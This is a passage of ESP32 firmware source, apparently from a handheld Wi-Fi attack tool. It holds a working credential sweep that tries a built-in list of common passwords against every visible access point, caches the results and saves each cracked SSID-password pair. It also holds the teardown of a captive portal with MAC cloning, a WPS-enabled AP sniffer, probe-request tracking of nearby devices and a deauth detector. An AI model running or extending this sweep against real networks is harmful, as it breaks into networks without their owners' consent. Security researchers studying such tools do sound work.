  if (txPowerRaised) esp_wifi_set_max_tx_power(origTxPower);
  server.stop();
  dns.stop();
  {
    esp_netif_t *apNetif = esp_netif_get_handle_from_ifkey("WIFI_AP_DEF");
    if (apNetif && origPortalDnsSaved)
      setPortalDns(apNetif, origPortalDns, origPortalDnsEn, nullptr, nullptr);
  }
  if (ccChanged) esp_wifi_set_country(&origPortalCc);
#if defined(ESP_IDF_VERSION_MAJOR) && \
    (ESP_IDF_VERSION_MAJOR > 4 || \
     (ESP_IDF_VERSION_MAJOR == 4 && ESP_IDF_VERSION_MINOR >= 4))
  {
    esp_err_t ir = esp_wifi_set_inactive_time(
        WIFI_IF_AP, origInactiveSaved ? origInactive : 0);
    if (ir != ESP_OK)
      Serial.printf("[PORTAL] inactive timeout restore err=%d\n", (int)ir);
  }
#endif
  lastPass = "";
  memset(visitors, 0, sizeof(visitors));
  visitorCount = 0;
  railClear();
  WiFi.softAPdisconnect(true);
  WiFi.disconnect(false, false);
  memset(gCloneMac, 0, sizeof(gCloneMac));
  restoreFactoryApMac();
  ui.waitRelease(400);
  restoreWifiDefaults();
  WiFi.mode(WIFI_OFF);
  {
    uint32_t relStart = millis();
    while (digitalRead(0) == LOW && (uint32_t)(millis() - relStart) < 1000)
      delay(10);
  }
}

const char *const kPtKeys[kPtKeyCount] = {
    "12345678",  "123456789", "1234567890", "password",
    "password1", "qwerty123", "11111111",   "00000000",
    "admin123",  "1234abcd",  "12345678a",  "internet"};

// Per-pair results live under cydpasstest/tft and cydpasstest/web as a
// bounded comma-separated list of M/H + 8-hex FNV-1a(ssid|bssid|pass) tokens.
// Each surface writes only its own key and reads both, so neither clobbers
// the other while pairs found by one are reused by the other. FIFO trim keeps
// each value at <= 3500 chars, under the 4000-byte NVS string limit.
static const int kPtCacheMax = 3500;
static String gPtCacheRaw;
static String gPtCacheOther;
static const char *gPtCacheSlot = nullptr;
static bool gPtCacheDirty = false;

static bool ptCacheBssidOk(const char *bkey) {
  if (!bkey || strlen(bkey) != 12) return false;
  for (int i = 0; i < 12; i++)
    if (bkey[i] != '0') return true;
  return false;
}

static void ptHashHex(const char *ssid, const char *bkey, const char *pass,
                      char *out) {
  uint32_t h = 2166136261u;
  auto add = [&](uint8_t b) {
    h ^= b;
    h *= 16777619u;
  };
  for (const char *p = ssid; *p; p++) add((uint8_t)*p);
  add(0xFF);
  for (const char *p = bkey; *p; p++) add((uint8_t)*p);
  add(0xFF);
  for (const char *p = pass ? pass : ""; *p; p++) add((uint8_t)*p);
  snprintf(out, 9, "%08lX", (unsigned long)h);
}

static int ptCacheScan(const String &raw, const char *suffix) {
  int state = 0;
  int st = 0;
  while (st < (int)raw.length()) {
    int en = raw.indexOf(',', st);
    if (en < 0) en = raw.length();
    if (en - st == 9 && (raw[st] == 'M' || raw[st] == 'H')) {
      bool same = true;
      for (int i = 0; i < 8; i++) {
        if (raw[st + 1 + i] != suffix[i]) { same = false; break; }
      }
      if (same) {
        if (raw[st] == 'H') return 2;
        state = 1;
      }
    }
    st = en + 1;
  }
  return state;
}

static int ptCacheState(const char *ssid, const char *bkey,
                        const char *pass) {
  if (!ptCacheBssidOk(bkey)) return 0;
  char suffix[9];
  ptHashHex(ssid, bkey, pass, suffix);
  int s = ptCacheScan(gPtCacheRaw, suffix);
  if (s == 2) return 2;
  int o = ptCacheScan(gPtCacheOther, suffix);
  return o > s ? o : s;
}

static void ptCacheTrim(String &s) {
  while (s.length() > kPtCacheMax) {
    int c = s.indexOf(',');
    if (c < 0) { s = ""; break; }
    s = s.substring(c + 1);
  }
}

static String ptCacheWithoutHits(const String &in) {
  String out;
  bool first = true;
  int st = 0;
  while (st < (int)in.length()) {
    int en = in.indexOf(',', st);
    if (en < 0) en = in.length();
    if (en > st) {
      bool drop = (en - st == 9 && in[st] == 'H');
      if (!drop) {
        if (!first) out += ",";
        first = false;
        out += in.substring(st, en);
      }
    }
    st = en + 1;
  }
  return out;
}

void ptCacheLoad(const char *surface) {
  gPtCacheSlot = surface;
  const char *other = strcmp(surface, "tft") == 0 ? "web" : "tft";
  gPtCacheRaw = "";
  gPtCacheOther = "";
  gPtCacheDirty = false;
  Preferences p;
  if (p.begin("cydpasstest", true)) {
    gPtCacheRaw = p.getString(surface, "");
    gPtCacheOther = p.getString(other, "");
    p.end();
  }
  ptCacheTrim(gPtCacheRaw);
  ptCacheTrim(gPtCacheOther);
}

bool ptCacheClear() {
  gPtCacheRaw = "";
  gPtCacheOther = "";
  gPtCacheDirty = false;
  bool ok = true;
  Preferences p;
  if (p.begin("cydpasstest", false)) {
    static const char *keys[] = {"tft", "web", "fail"};
    for (int i = 0; i < 3; i++) {
      if (p.isKey(keys[i]) && !p.remove(keys[i])) ok = false;
    }
    p.end();
  } else {
    ok = false;
  }
  return ok;
}

void ptCacheForgetHits() {
  static const char *keys[] = {"tft", "web"};
  Preferences p;
  if (p.begin("cydpasstest", false)) {
    for (int i = 0; i < 2; i++) {
      if (!p.isKey(keys[i])) continue;
      String old = p.getString(keys[i], "");
      String now = ptCacheWithoutHits(old);
      if (now != old) {
        if (now.length() == 0 || p.putString(keys[i], now) != now.length())
          p.remove(keys[i]);
      }
    }
    p.end();
  }
  if (gPtCacheSlot) {
    gPtCacheRaw = ptCacheWithoutHits(gPtCacheRaw);
    gPtCacheOther = ptCacheWithoutHits(gPtCacheOther);
  }
}

bool ptCacheHas(const char *ssid, const char *bkey, const char *pass) {
  return ptCacheState(ssid, bkey, pass) > 0;
}

bool ptCacheIsHit(const char *ssid, const char *bkey, const char *pass) {
  return ptCacheState(ssid, bkey, pass) == 2;
}

void ptCacheMark(const char *ssid, const char *bkey, const char *pass,
                 bool hit) {
  if (!ptCacheBssidOk(bkey)) return;
  char suffix[9];
  ptHashHex(ssid, bkey, pass, suffix);
  char rec[10];
  rec[0] = hit ? 'H' : 'M';
  memcpy(rec + 1, suffix, 8);
  rec[9] = 0;
  String out;
  bool first = true;
  bool found = false;
  int st = 0;
  while (st < (int)gPtCacheRaw.length()) {
    int en = gPtCacheRaw.indexOf(',', st);
    if (en < 0) en = gPtCacheRaw.length();
    if (en > st) {
      bool same = false;
      if (en - st == 9 && (gPtCacheRaw[st] == 'M' || gPtCacheRaw[st] == 'H')) {
        same = true;
        for (int i = 0; i < 8; i++) {
          if (gPtCacheRaw[st + 1 + i] != suffix[i]) { same = false; break; }
        }
      }
      if (same) {
        if (found) { st = en + 1; continue; }
        found = true;
        if (gPtCacheRaw[st] == 'H' && !hit) {
          rec[0] = 'H';
        }
      }
      if (!first) out += ",";
      first = false;
      out += same ? String(rec) : gPtCacheRaw.substring(st, en);
    }
    st = en + 1;
  }
  if (!found) {
    if (!first) out += ",";
    out += rec;
  }
  ptCacheTrim(out);
  if (out != gPtCacheRaw) {
    gPtCacheRaw = out;
    gPtCacheDirty = true;
  }
}

void ptCacheFlush() {
  if (!gPtCacheDirty || !gPtCacheSlot) return;
  if (gPtCacheRaw.length() > kPtCacheMax) ptCacheTrim(gPtCacheRaw);
  Preferences p;
  if (!p.begin("cydpasstest", false)) return;
  size_t n = p.putString(gPtCacheSlot, gPtCacheRaw);
  p.end();
  if (n == gPtCacheRaw.length()) gPtCacheDirty = false;
}

void credTest(UI &ui) {
  ui.screensaverReset();
  // Fast sweep: the five usual suspects against every visible AP.
  // 3800 ms per key with a 1200 ms early-fail grace when the AP rejects.
  static const int quickIdx[] = {0, 1, 2, 3, 6};
  const int keyCount = sizeof(quickIdx) / sizeof(quickIdx[0]);

  static const char *opts[] = {"RUN SWEEP", "CLEAR CACHE"};
  int opt = ui.menu("PASS TEST", opts, 2, true);
  if (opt < 0) {
    ui.waitRelease(400);
    restoreWifiDefaults();
    WiFi.mode(WIFI_OFF);
    return;
  }
  if (opt == 1) {
    bool cleared = ptCacheClear();
    TFT_eSPI &ft = ui.tft();
    auto drawCleared = [&]() {
      ft.fillScreen(C_BG);
      ui.header("PASS TEST", true);
      ft.setTextDatum(TL_DATUM);
      ft.setTextColor(cleared ? C_GOOD : C_BAD, C_BG);
      ft.drawString(cleared ? "cache cleared" : "clear failed", 12, 60, 2);
      ft.setTextColor(C_MUTED, C_BG);
      ft.drawString(cleared ? "every network is tested again"
                            : "cache was not changed",
                    12, 86, 1);
      ui.footer("TAP = BACK");
    };
    drawCleared();
    int fx, fy;
    ssWaitTapDraw(ui, fx, fy, true, drawCleared);
    ui.waitRelease(400);
    return;
  }
  ptCacheLoad("tft");

  Net nets[24];
  TFT_eSPI &t = ui.tft();
  int W = t.width();
  int H = t.height();

  t.fillScreen(C_BG);
  ui.header("PASS SWEEP", true);
  t.setTextDatum(TL_DATUM);
  t.setTextColor(C_MUTED, C_BG);
  t.drawString("Scanning 2.4 GHz...", 12, 48, 2);

  int n = scanNets(nets, 24, &ui);
  if (n < 0) return;
  if (n == 0) {
    auto drawNoNets = [&]() {
      t.fillScreen(C_BG);
      ui.header("PASS SWEEP", true);
      t.setTextDatum(TL_DATUM);
      t.setTextColor(C_BAD, C_BG);
      t.drawString("No networks found.", 12, 60, 2);
      ui.footer("BOOT = BACK");
    };
    drawNoNets();
    int x, y;
    ssWaitTapDraw(ui, x, y, true, drawNoNets);
    ui.waitRelease(400);
    restoreWifiDefaults();
    WiFi.mode(WIFI_OFF);
    return;
  }

  WiFi.mode(WIFI_STA);
  WiFi.disconnect(false, true);
  WiFi.setAutoReconnect(false);
  delay(100);

  t.fillScreen(C_BG);
  ui.header("PASS SWEEP", true);
  t.setTextDatum(TL_DATUM);
  t.setTextColor(C_MUTED, C_BG);
  t.drawString("5 common keys x visible APs", 12, 40, 1);
  ui.footer("BOOT / TAP = STOP");

  bool stop = false;
  int foundCount = 0;
  int checked = 0;
  int skipped = 0;

  auto drawSweepBase = [&]() {
    t.fillScreen(C_BG);
    ui.header("PASS SWEEP", true);
    t.setTextDatum(TL_DATUM);
    t.setTextColor(C_MUTED, C_BG);
    t.drawString("5 common keys x visible APs", 12, 40, 1);
    ui.footer("BOOT / TAP = STOP");
  };
  auto drawApProgress = [&](const Net &net, int ni, int pi) {
    drawSweepBase();
    t.setTextDatum(TL_DATUM);
    t.setTextColor(C_MUTED, C_BG);
    char line[40];
    snprintf(line, sizeof(line), "AP %d / %d", ni + 1, n);
    t.drawString(line, 12, 60, 1);
    if (skipped > 0) {
      char skbuf[20];
      snprintf(skbuf, sizeof(skbuf), "skipped %d", skipped);
      t.setTextColor(C_MUTED, C_BG);
      t.drawString(skbuf, W - 96, 60, 1);
    }
    char sbuf[40];
    ui.textFit(net.ssid.c_str(), sbuf, sizeof(sbuf), W - 24, 2);
    t.setTextColor(C_TEXT, C_BG);
    t.drawString(sbuf, 12, 74, 2);
    if (pi < 0) {
      t.setTextColor(C_AMBER, C_BG);
      t.drawString("open ap - trying", 12, 108, 1);
    } else {
      t.setTextColor(C_MUTED, C_BG);
      char kline[28];
      snprintf(kline, sizeof(kline), "key %d / %d", pi + 1, keyCount);
      t.drawString(kline, 12, 102, 1);
      t.setTextColor(C_AMBER, C_BG);
      t.drawString(kPtKeys[quickIdx[pi]], 12, 114, 4);
    }
  };

  enum { WC_OK = 0, WC_FAIL, WC_TRANSIENT, WC_TIMEOUT, WC_STOP };
  auto waitConnect = [&](uint32_t ms, const std::function<void()> &redraw) {
    uint32_t start = millis();
    uint32_t slept = 0;
    for (;;) {
      uint32_t t0 = millis();
      if (ssActive(ui, 25)) {
        slept += millis() - t0;
        continue;
      }
      if (ssJustWoke(ui)) {
        redraw();
        continue;
      }
      uint32_t elapsed = millis() - start - slept;
      if (elapsed >= ms) return WC_TIMEOUT;
      wl_status_t st = WiFi.status();
      if (st == WL_CONNECTED) return WC_OK;
      if (elapsed > 1200 && st == WL_CONNECT_FAILED) return WC_FAIL;
      if (elapsed > 1200 && st == WL_NO_SSID_AVAIL) return WC_TRANSIENT;
      if (digitalRead(0) == LOW || ui.exitRequested(true)) {
        WiFi.disconnect(false, true);
        ui.waitRelease(400);
        stop = true;
        return WC_STOP;
      }
      if (ui.touch().pressed()) {
        WiFi.disconnect(false, true);
        ui.waitRelease(400);
        stop = true;
        return WC_STOP;
      }
      delay(25);
    }
  };

  auto waitAwake = [&]() {
    while (ssActive(ui)) {}
    (void)ssJustWoke(ui);
  };

  for (int ni = 0; ni < n && !stop; ni++) {
    waitAwake();
    if (ui.exitRequested(true)) { stop = true; break; }
    Net &net = nets[ni];
    if (net.hidden) continue;
    char bkey[13];
    snprintf(bkey, sizeof(bkey), "%02X%02X%02X%02X%02X%02X", net.bssid[0],
             net.bssid[1], net.bssid[2], net.bssid[3], net.bssid[4],
             net.bssid[5]);
    const char *ssid = net.ssid.c_str();
    int hitSlot = -1;
    if (net.open) {
      if (ptCacheIsHit(ssid, bkey, "(open)")) hitSlot = kPtOpenSlot;
    } else {
      for (int slot = 0; slot < kPtKeyCount; slot++) {
        if (ptCacheIsHit(ssid, bkey, kPtKeys[slot])) {
          hitSlot = slot;
          break;
        }
      }
    }
    if (hitSlot >= 0) {
      skipped++;
      foundCount++;
      const char *hitPass =
          hitSlot == kPtOpenSlot ? "(open)" : kPtKeys[hitSlot];
      waitAwake();
      drawSweepBase();
      t.setTextDatum(TL_DATUM);
      t.setTextColor(C_MUTED, C_BG);
      char line[40];
      snprintf(line, sizeof(line), "AP %d / %d", ni + 1, n);
      t.drawString(line, 12, 60, 1);
      char sbuf[40];
      ui.textFit(ssid, sbuf, sizeof(sbuf), W - 24, 2);
      t.setTextColor(C_TEXT, C_BG);
      t.drawString(sbuf, 12, 74, 2);
      t.setTextColor(C_AMBER, C_BG);
      t.drawString("cached hit - skipped", 12, 110, 1);
      char pbuf[40];
      ui.textFit(hitPass, pbuf, sizeof(pbuf), W - 24, 2);
      t.setTextColor(C_GOOD, C_BG);
      t.drawString(pbuf, 12, 124, 2);
      t.setTextColor(C_MUTED, C_BG);
      char fbuf[24];
      snprintf(fbuf, sizeof(fbuf), "skipped %d", skipped);
      t.drawString(fbuf, 12, 150, 1);
      if (!ssActive(ui) && (digitalRead(0) == LOW || ui.touch().pressed())) {
        ui.waitRelease(400);
        stop = true;
        break;
      }
      continue;
    }
    bool allCached = true;
    if (net.open) {
      allCached = ptCacheHas(ssid, bkey, "(open)");
    } else {
      for (int pi = 0; pi < keyCount; pi++) {
        if (!ptCacheHas(ssid, bkey, kPtKeys[quickIdx[pi]])) {
          allCached = false;
          break;
        }
      }
    }
    if (allCached) {
      skipped++;
      if (!ssActive(ui) && (digitalRead(0) == LOW || ui.touch().pressed())) {
        ui.waitRelease(400);
        stop = true;
        break;
      }
      continue;
    }
    checked++;

    bool got = false;
    const char *gotPass = nullptr;
    bool apGone = false;

    if (net.open) {
      auto redraw = [&]() { drawApProgress(net, ni, -1); };
      waitAwake();
      redraw();
      WiFi.disconnect(false, true);
      delay(30);
      WiFi.begin(net.ssid.c_str(), nullptr, net.ch, net.bssid);
      int wr = waitConnect(3000, redraw);
      if (wr == WC_OK) {
        got = true;
        gotPass = "(open)";
      } else if (wr == WC_FAIL || wr == WC_TIMEOUT) {
        ptCacheMark(ssid, bkey, "(open)", false);
      } else if (wr == WC_TRANSIENT) {
        apGone = true;
      }
      WiFi.disconnect(false, true);
      delay(30);
    } else {
      for (int pi = 0; pi < keyCount && !stop && !got; pi++) {
        int slot = quickIdx[pi];
        const char *key = kPtKeys[slot];
        if (ptCacheHas(ssid, bkey, key)) {
          skipped++;
          continue;
        }
        auto redraw = [&]() { drawApProgress(net, ni, pi); };
        waitAwake();
        redraw();

        WiFi.disconnect(false, true);
        delay(30);
        WiFi.begin(net.ssid.c_str(), key, net.ch, net.bssid);
        int wr = waitConnect(3800, redraw);
        if (wr == WC_OK) {
          got = true;
          gotPass = key;
        } else if (wr == WC_FAIL || wr == WC_TIMEOUT) {
          ptCacheMark(ssid, bkey, key, false);
        } else if (wr == WC_TRANSIENT) {
          apGone = true;
          break;
        }
        WiFi.disconnect(false, true);
        delay(30);

        if (!ssActive(ui) && ui.touch().pressed()) {
          ui.waitRelease(400);
          stop = true;
        }
      }
    }

    if (got && gotPass) {
      ptCacheMark(ssid, bkey, gotPass, true);
      foundCount++;
      saveCred(net.ssid, String(gotPass));
#ifdef CYD_DEBUG
      Serial.printf("[SWEEP] %s -> %s\n", net.ssid.c_str(), gotPass);
#endif

      // Network and key side by side. Long keys drop to the small font so
      // the full value still fits the panel width.
      t.fillRect(0, 146, W, 62, C_BG);
      t.setTextColor(C_MUTED, C_BG);
      t.drawString("SSID", 12, 150, 1);
      t.drawString("PASSWORD", 124, 150, 1);

      char nbuf[32];
      char pbuf[40];
      ui.textFit(net.ssid.c_str(), nbuf, sizeof(nbuf), 104, 1);
      uint8_t psz = strlen(gotPass) > 16 ? 1 : 2;
      ui.textFit(gotPass, pbuf, sizeof(pbuf), W - 132, psz);
      t.setTextColor(C_TEXT, C_BG);
      t.drawString(nbuf, 12, 164, 1);
      t.setTextColor(C_GOOD, C_BG);
      t.drawString(pbuf, 124, 164, psz);

      t.setTextColor(C_AMBER, C_BG);
      char fbuf[24];
      snprintf(fbuf, sizeof(fbuf), "found %d", foundCount);
      t.drawString(fbuf, 12, 190, 1);
      delay(650);
    } else if (!stop) {
      t.setTextColor(C_MUTED, C_BG);
      t.drawString(apGone ? "ap unavailable" : "no match", 12, 160, 1);
    }

    char fbuf[24];
    snprintf(fbuf, sizeof(fbuf), "found %d", foundCount);
    t.setTextColor(C_AMBER, C_BG);
    t.drawString(fbuf, 12, 208, 1);
    ptCacheFlush();
  }

  ptCacheFlush();
  ui.waitRelease(400);
  restoreWifiDefaults();
  WiFi.mode(WIFI_OFF);
  while (ssActive(ui)) {}
  (void)ssJustWoke(ui);

  auto drawDone = [&]() {
    t.fillScreen(C_BG);
    ui.header("PASS SWEEP", true);
    t.setTextDatum(TL_DATUM);
    t.setTextColor(stop ? C_AMBER : C_GOOD, C_BG);
    t.drawString(stop ? "STOPPED" : "SWEEP DONE", 12, 52, 4);

    t.setTextColor(C_MUTED, C_BG);
    t.drawString("checked", 12, 96, 1);
    t.setTextColor(C_TEXT, C_BG);
    char nbuf[20];
    snprintf(nbuf, sizeof(nbuf), "%d", checked);
    t.drawString(nbuf, 12, 108, 2);

    t.setTextColor(C_MUTED, C_BG);
    t.drawString("found", 120, 96, 1);
    t.setTextColor(C_AMBER, C_BG);
    char fbuf[20];
    snprintf(fbuf, sizeof(fbuf), "%d", foundCount);
    t.drawString(fbuf, 120, 108, 2);

    t.setTextColor(C_MUTED, C_BG);
    char kbuf[28];
    snprintf(kbuf, sizeof(kbuf), "tested %d  skipped %d", checked, skipped);
    t.drawString(kbuf, 12, 138, 1);
    t.drawString("matches are in SAVED CREDS", 12, 152, 1);
    ui.footer("TAP = BACK");
  };
  drawDone();
  int x, y;
  ssWaitTapDraw(ui, x, y, true, drawDone);
  ui.waitRelease(400);
}

// ---------------------------------------------------------------------------
// WPS scan - sniff beacons and keep APs advertising the WPS vendor IE.
// ---------------------------------------------------------------------------

namespace {
portMUX_TYPE gWpsMux = portMUX_INITIALIZER_UNLOCKED;

struct WpsAp {
  char ssid[33];
  uint8_t bssid[6];
  uint8_t ch;
  int8_t rssi;
};

WpsAp gWps[24];
int gWpsFound = 0;

void IRAM_ATTR wpsSniffer(void *buf, wifi_promiscuous_pkt_type_t type) {
  if (type != WIFI_PKT_MGMT) return;
  const wifi_promiscuous_pkt_t *pkt = (const wifi_promiscuous_pkt_t *)buf;
  const uint8_t *f = pkt->payload;
  int len = pkt->rx_ctrl.sig_len;
  if (len < 38) return;
  if ((f[0] & 0xF0) != 0x80) return;   // beacon frames only

  uint8_t bssid[6];
  memcpy(bssid, f + 16, 6);

  char ssid[33] = {0};
  bool hasWps = false;
  int pos = 36;
  while (pos + 2 <= len) {
    uint8_t id = f[pos];
    uint8_t elen = f[pos + 1];
    if (pos + 2 + elen > len) break;

    if (id == 0 && elen > 0 && elen <= 32 && pos + 2 + elen <= len) {
      memcpy(ssid, f + pos + 2, elen);
      ssid[elen] = 0;
      for (int i = 0; i < elen; i++) {
        uint8_t c = (uint8_t)ssid[i];
        if (c < 0x20 || c == 0x7F) ssid[i] = '.';
      }
    }

    if (id == 0xDD && elen >= 4 && f[pos + 2] == 0x00 &&
        f[pos + 3] == 0x50 && f[pos + 4] == 0xF2 && f[pos + 5] == 0x04) {
      hasWps = true;
    }
    pos += 2 + elen;
  }
  if (!hasWps) return;

  portENTER_CRITICAL_ISR(&gWpsMux);
  for (int i = 0; i < gWpsFound; i++) {
    if (memcmp(gWps[i].bssid, bssid, 6) == 0) {
      gWps[i].rssi = (int8_t)pkt->rx_ctrl.rssi;
      portEXIT_CRITICAL_ISR(&gWpsMux);
      return;
    }
  }
  if (gWpsFound < 24) {
    WpsAp &ap = gWps[gWpsFound];
    memcpy(ap.bssid, bssid, 6);
    memcpy(ap.ssid, ssid, sizeof(ap.ssid));
    ap.ch = (uint8_t)pkt->rx_ctrl.channel;
    ap.rssi = (int8_t)pkt->rx_ctrl.rssi;
    gWpsFound++;
  }
  portEXIT_CRITICAL_ISR(&gWpsMux);
}
}  // namespace

void wpsScan(UI &ui) {
  ui.screensaverReset();
  TFT_eSPI &t = ui.tft();
  int W = t.width();
  int H = t.height();
  uint8_t hopMax = hopMaxChannel();

  while (true) {
    portENTER_CRITICAL(&gWpsMux);
    gWpsFound = 0;
    memset(gWps, 0, sizeof(gWps));
    portEXIT_CRITICAL(&gWpsMux);

    auto drawScanBase = [&]() {
      t.fillScreen(C_BG);
      ui.header("WPS SCAN", true);
      t.setTextDatum(TL_DATUM);
      t.setTextColor(C_MUTED, C_BG);
      t.drawString("Sniffing beacons for WPS IE...", 12, 44, 1);
      t.drawString("BOOT = STOP", 12, 58, 1);
    };
    drawScanBase();

    WiFi.mode(WIFI_STA);
    WiFi.disconnect();
    delay(120);

    wifi_promiscuous_filter_t filter;
    filter.filter_mask = WIFI_PROMIS_FILTER_MASK_MGMT;
    esp_wifi_set_promiscuous_filter(&filter);
    esp_wifi_set_promiscuous_rx_cb(wpsSniffer);
    esp_wifi_set_promiscuous(true);

    uint32_t start = millis();
    uint32_t lastDraw = 0;
    uint32_t wakeGuard = 0;
    bool cancelled = false;
    while (millis() - start < 15000) {
      bool asleep = ssActive(ui);
      if (!asleep && ui.screensaverJustWoke()) {
        ui.touch().clearLatch();
        wakeGuard = millis() + 250;   // swallow the wake tap
        drawScanBase();
        lastDraw = 0;
      }
      if ((int32_t)(wakeGuard - millis()) <= 0) {
        if (digitalRead(0) == LOW || ui.exitRequested(false)) {
          cancelled = true;
          break;
        }
        int tx0 = 0, ty0 = 0;
        if (ui.touch().read(tx0, ty0)) {
          ui.waitRelease(400);
          ui.touch().clearLatch();
          cancelled = true;
          break;
        }
      }

      int ch = 1 + ((millis() - start) / 600) % hopMax;
      esp_wifi_set_channel(ch, WIFI_SECOND_CHAN_NONE);

      if (!asleep && (int32_t)(wakeGuard - millis()) <= 0 &&
          millis() - lastDraw > 250) {
        lastDraw = millis();
        portENTER_CRITICAL(&gWpsMux);
        int found = gWpsFound;
        portEXIT_CRITICAL(&gWpsMux);

        t.fillRect(0, 80, W, 60, C_BG);
        t.setTextDatum(TL_DATUM);
        t.setTextColor(C_GREEN, C_BG);
        char buf[32];
        snprintf(buf, sizeof(buf), "channel %d", ch);
        t.drawString(buf, 12, 82, 2);
        t.setTextColor(C_AMBER, C_BG);
        snprintf(buf, sizeof(buf), "%d WPS APs", found);
        t.drawString(buf, 12, 106, 2);
      }
      delay(40);
    }

    esp_wifi_set_promiscuous(false);
    esp_wifi_set_promiscuous_rx_cb(nullptr);
    waitBootRelease(1500);
    if (cancelled) {
      ui.waitRelease(400);
      restoreWifiDefaults();
      WiFi.mode(WIFI_OFF);
      return;
    }

    while (ssActive(ui)) delay(10);
    ssJustWoke(ui);

    WpsAp results[24];
    int count;
    portENTER_CRITICAL(&gWpsMux);
    count = gWpsFound;
    memcpy(results, gWps, sizeof(WpsAp) * count);
    portEXIT_CRITICAL(&gWpsMux);

    int top = 58;
    int rowH = 30;
    int visible = (H - top - FOOTER_H) / rowH;
    if (visible < 1) visible = 1;
    int first = 0;
    auto drawResults = [&]() {
      t.fillScreen(C_BG);
      ui.header("WPS SCAN", true);
      t.setTextDatum(TL_DATUM);
      t.setTextColor(C_MUTED, C_BG);
      char head[40];
      snprintf(head, sizeof(head), "%d WPS-enabled APs", count);
      t.drawString(head, 12, 40, 1);
      if (count == 0) {
        t.setTextColor(C_BAD, C_BG);
        t.drawString("No WPS APs found.", 12, 68, 2);
        ui.footer("TAP = RESCAN      BOOT = BACK");
        return;
      }
      if (first > count - visible) first = count - visible;
      if (first < 0) first = 0;
      for (int i = 0; i < visible && first + i < count; i++) {
        int idx = first + i;
        int y = top + i * rowH;
        uint16_t bg = (i & 1) ? C_PANEL : C_BG;
        t.fillRect(0, y, W, rowH - 1, bg);

        char right[20];
        snprintf(right, sizeof(right), "2.4G ch%u %d", results[idx].ch,
                 results[idx].rssi);
        int rightW = t.textWidth(right, 2);
        int ssidMax = W - 34 - rightW - 10 - 8;
        if (ssidMax < 40) ssidMax = 40;

        char ssid[40];
        ui.textFit(results[idx].ssid[0] ? results[idx].ssid : "(hidden)", ssid,
                   sizeof(ssid), ssidMax, 2);

        t.setTextDatum(TL_DATUM);
        t.setTextColor(C_TEXT, bg);
        t.drawString(ssid, 10, y + 2, 2);

        t.setTextDatum(TR_DATUM);
        t.setTextColor(C_AMBER, bg);
        t.drawString(right, W - 34, y + 2, 2);
      }
      if (count > visible) {
        t.fillTriangle(W - 24, top + 9, W - 10, top + 9, W - 17, top + 1, C_AMBER);
        int by = top + (visible - 1) * rowH + 20;
        t.fillTriangle(W - 24, by, W - 10, by, W - 17, by + 8, C_AMBER);
      }
      ui.footer(count > visible ? "2.4G  EDGE=SCROLL TAP=RESCAN X=BACK"
                                : "2.4G ONLY  TAP=RESCAN  BOOT=BACK");
    };
    for (;;) {
      drawResults();
      int x = 0, y = 0;
      int wr = ssWaitTapDraw(ui, x, y, true, drawResults);
      if (wr != SS_WAIT_TAP) {
        ui.waitRelease(400);
        restoreWifiDefaults();
        WiFi.mode(WIFI_OFF);
        return;
      }
      if (count == 0) break;
      if (count > visible && x > W - 30) {
        if (y < H / 2) {
          if (first > 0) first--;
        } else {
          if (first + visible < count) first++;
        }
        continue;
      }
      break;
    }
  }
}

// ---------------------------------------------------------------------------
// Passive recon: probe requests, channel density, deauth detector
// ---------------------------------------------------------------------------
namespace {
portMUX_TYPE gReconMux = portMUX_INITIALIZER_UNLOCKED;

struct ProbeDev {
  uint8_t mac[6];
  char ssid[24];
  int8_t rssi;
  uint32_t last;
};
ProbeDev gProbes[40];
volatile int gProbeCount = 0;
volatile uint32_t gProbeFrames = 0;

volatile uint32_t gChFrames[14] = {0};

volatile uint32_t gDeauthCount = 0;
volatile uint32_t gDisassocCount = 0;
struct IdsEvent {
  uint8_t src[6];
  uint8_t dst[6];
  uint8_t ch;
  uint8_t kind;
  uint32_t at;
};
IdsEvent gIds[8];
volatile int gIdsTotal = 0;

void IRAM_ATTR probeCb(void *buf, wifi_promiscuous_pkt_type_t type) {
  if (type != WIFI_PKT_MGMT) return;
  const wifi_promiscuous_pkt_t *pkt = (const wifi_promiscuous_pkt_t *)buf;
  const uint8_t *f = pkt->payload;
  int len = pkt->rx_ctrl.sig_len;
  if (len < 24) return;
  if ((f[0] & 0xF0) != 0x40) return;             // probe request only
  const uint8_t *mac = f + 10;
  if (mac[0] & 1) return;

  char ss[24] = "";
  int pos = 24;
  while (pos + 2 <= len) {
    uint8_t id = f[pos];
    uint8_t el = f[pos + 1];
    if (pos + 2 + el > len) break;
    if (id == 0) {
      int c = el > 23 ? 23 : el;
      memcpy(ss, f + pos + 2, c);
      ss[c] = 0;
      break;
    }
    pos += 2 + el;
  }

  int8_t rssi = (int8_t)pkt->rx_ctrl.rssi;
  uint32_t now = millis();
  portENTER_CRITICAL_ISR(&gReconMux);
  gProbeFrames++;
  for (int i = 0; i < gProbeCount; i++) {
    if (memcmp(gProbes[i].mac, mac, 6) == 0) {
      gProbes[i].rssi = rssi;
      gProbes[i].last = now;
      if (ss[0]) {
        strncpy(gProbes[i].ssid, ss, sizeof(gProbes[i].ssid) - 1);
        gProbes[i].ssid[sizeof(gProbes[i].ssid) - 1] = 0;
      }
      portEXIT_CRITICAL_ISR(&gReconMux);
      return;
    }
  }
  if (gProbeCount < 40) {
    ProbeDev &d = gProbes[gProbeCount];
    memcpy(d.mac, mac, 6);
    strncpy(d.ssid, ss, sizeof(d.ssid) - 1);
    d.ssid[sizeof(d.ssid) - 1] = 0;
    d.rssi = rssi;
    d.last = now;
    gProbeCount++;
  }
  portEXIT_CRITICAL_ISR(&gReconMux);
}

void IRAM_ATTR chanCb(void *buf, wifi_promiscuous_pkt_type_t type) {
  const wifi_promiscuous_pkt_t *pkt = (const wifi_promiscuous_pkt_t *)buf;
  uint8_t ch = pkt->rx_ctrl.channel;
  if (ch >= 1 && ch <= 13) {
    portENTER_CRITICAL_ISR(&gReconMux);
    gChFrames[ch]++;
    portEXIT_CRITICAL_ISR(&gReconMux);
  }
}

void IRAM_ATTR idsCb(void *buf, wifi_promiscuous_pkt_type_t type) {
  if (type != WIFI_PKT_MGMT) return;
  const wifi_promiscuous_pkt_t *pkt = (const wifi_promiscuous_pkt_t *)buf;
  const uint8_t *f = pkt->payload;
  int len = pkt->rx_ctrl.sig_len;
  if (len < 24) return;
  uint8_t st = (f[0] >> 4) & 0x0F;
  if (st != 10 && st != 12) return;              // disassoc / deauth

  portENTER_CRITICAL_ISR(&gReconMux);
  if (st == 12) gDeauthCount++;
  else gDisassocCount++;
  IdsEvent &e = gIds[gIdsTotal % 8];
  memcpy(e.dst, f + 4, 6);
